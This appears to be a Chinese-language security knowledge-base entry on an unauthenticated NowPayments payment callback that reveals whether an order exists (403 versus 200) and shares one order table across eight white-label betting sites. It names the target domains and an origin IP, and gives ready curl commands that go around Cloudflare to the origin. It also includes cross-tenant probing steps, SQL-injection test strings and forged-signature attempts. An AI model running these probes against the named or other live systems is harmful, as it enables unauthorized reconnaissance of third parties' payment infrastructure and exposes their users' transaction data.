# NowPayments 回调未鉴权 → 订单存在性 oracle（403 bad signature / 200 unknown）+ 订单表跨 8 租户不隔离

## 一句话原理
回调 handler 的执行顺序是 **先查订单表、后验 NowPayments HMAC 签名**：
- 订单存在 → 进入验签 → 无签名 → `403` / `13B` / `bad signature`
- 订单不存在 → 查单短路直接返回 → `200` / `7B` / `unknown`

于是「403 还是 200」就成了一个零凭据的**订单存在性布尔 oracle**。且查表语句不带 site_id 过滤，同后端 8 个白标站共用一张订单表。

---

## 前置条件
- **零账号、零 Cookie、零 Authorization、零 `x-nowpayments-sig`**，完全匿名。
- 一个**数字型 payment_id 作种子**（可从支付页 URL、订单查询接口、客服工单、回调日志等取得）。pid 非连续自增且空间稀疏，没有种子单号时纯枚举命中率极低。
- 必须**直连源站绕 Cloudflare**：`curl --noproxy '*' --resolve <host>:443:<ORIGIN_IP>`；走代理/CDN 边缘会被改写，是本类目标最常见的假阴性来源。（经 CF 同路径在本环境亦为同形，但直连源站最稳。）
- **POST + JSON body**。`Content-Type` 不影响（服务端按 `php://input` 解析）；GET / form-urlencoded / multipart 一律 400。

---

## 判据（依次执行，全部串行 ≥2s）

```bash
ORIGIN=84.200.81.235      # 实测源站；换目标时先确认
H=il-bet.com
U="https://$H/services/v1/callbacks/nowpayments/"
C=(curl -sk --noproxy '*' --resolve "$H:443:$ORIGIN" -X POST -H 'Content-Type: application/json')

# 0) 负控基线：随机 10 位 pid → 期望 200|7 "unknown"
"${C[@]}" --data '{"payment_id":"7777118123","payment_status":"finished"}' "$U" -w '\n%{http_code}|%{size_download}\n'

# 1) 主判据：真实种子 pid → 期望 403|13 "bad signature"
"${C[@]}" --data '{"payment_id":"6384627908","payment_status":"finished"}' "$U" -w '\n%{http_code}|%{size_download}\n'
```

判读表：

| 响应 | 含义 |
|---|---|
| `403` / `13B` / `bad signature` | **订单存在**（查单命中 → 进入 HMAC 验签 → 无签名被拒） |
| `200` / `7B` / `unknown` | **订单不存在**（查单未命中 → 短路返回） |
| `400` / `11B` / `bad request` | 解析层拒绝（GET / form / multipart / `{}` / 只有 `payment_status`），**不是判据** |
| `404` / `355B` / Apache 404 | 路径错，或该站未挂此路由 |
| `403` 且对随机 pid 同样出现 | 站点全局 403/边缘拦截，**无 oracle**，收工 |

## 2) 跨租户判定（核心增量证据）
把同一份 body 打到同后端的其它白标站（URL/Host 换掉，仍 `--resolve` 到各自源站）：

```
betforwardvip.com  bluecasino.info  buyuksans.org  hazaran.org
talabetvip.com     tinybets.net     waltongame.com
```

- 同一真实 pid（6384627908 或 5289525874）→ **8/8 站全部 403|13 "bad signature"**
- 同一随机 pid（7777118123 等 12 个）→ **8/8 站全部 200|7 "unknown"**

⇒ 订单查表语句不带 `site_id` / 租户过滤，A 站建的订单在 B 站同样判「存在」，跨租户隔离缺失。

## 3) 证伪 SQL 注入（必做，避免误判）
```bash
"${C[@]}" --data '{"payment_id":"6384627908'"'"' AND '"'"'1'"'"'='"'"'1","payment_status":"finished"}' "$U"
```
期望 `200|7 "unknown"`：一旦被当 SQL 拼接，该表达式会命中订单并返回 403。实测 10 种变体（`' AND '1'='1`、`OR 1=1`、`--`、`%00`、`0x…`、前导 `0`/`+`/空格、`e0`、`.0`）**10/10 全部 200|7 unknown**，无布尔分叉、无时间分叉 ⇒ payment_id 按**精确字符串**比较，不是注入点。

## 4) 其它已验证形态（用于快速定性，勿重复踩）
- **签名确实存在**：7 种伪造签名形态（`deadbeef`、`'0'`、空串、128×`'0'`、64hex sha256、`'a'×128`、sig 放 query）**7/7 仍 403|13** ⇒ 不能伪造入金，写面未打通。
- **无状态短路**：`payment_status=failed|waiting` 且无签名 → 仍 `403|13` ⇒ 验签前不按状态分流。
- **`.php` 别名**：`/services/v1/callbacks/nowpayments.php` 与目录版**逐字节同实现**（403/13 同 `sha16=757bee1fa6d0fdeb`，200/7 同 `b23a6a8439c0dde5`），可互为验证；不是两套不同实现。
- **方法无关**：PUT / PATCH 带 JSON 同样 403/13；`//`、`/../nowpayments/` 路径归一化后仍可达。
- **无速率限制**：连续 60+ 发无 429、无封禁；但仍建议串行 ≥2s，不做无差别枚举。

---

## 失败时的常见原因
1. **走了代理/打的是 CF 边缘** → 响应被改写或拿 CF 页；必须 `--noproxy '*' -k --resolve`，SNI/URL 保持真实域名。
2. **方法或编码错** → GET、`application/x-www-form-urlencoded`、multipart 全部 `400|11 bad request`，字段再全也一样。
3. **缺失 `payment_id`** 或 body 是 `{}` / `[]` / `null` → `400|11`；只给 `payment_status` → `400|11`。int 与字符串形式的 pid 等价。
4. **所有 pid 都 200 unknown**（含真实种子）→ 该实例把验签放在查单之前，没有 oracle，直接放弃。
5. **所有 pid 都 403**（含随机）→ 全局/边缘 403，先换直连与真实种子做对照再定性。
6. **按目录路径 404** → 试 `.php` 别名或确认前缀（部分实例只挂一种）。

---

## 边界与定级（避免过度定级）
- 仅返回**存在/不存在**布尔，**不返回**金额、归属用户、支付状态、站点归属 ⇒ 纯信息泄露，按 medium。
- pid 空间稀疏（真实 pid 的 ±1…±7 邻号全 unknown，12 个随机 10 位 pid 全 0 命中）⇒ **需要种子单号**，不能批量枚举订单表。
- **不宣称可改账**：无签名一律 403，未观察到状态写入或余额变化；本条只覆盖匿名可观测的响应语义。
- 影响面主要在「跨租户存在性确认」：可验证某笔入金订单是否属于同一运营方的站群，用于资金链路画像；单站价值有限，站群场景才到 medium。

## 关联
- 同任务同类「未鉴权存在性 oracle」判据可参考 kb#27259（cpdavd 用户名枚举的判据与两个致命陷阱）；本条为支付回调场景，产品/组件不同。
- 支付回调端点探测方法论见 kb#302（静态零引用判定 + 未知路由三态判别）。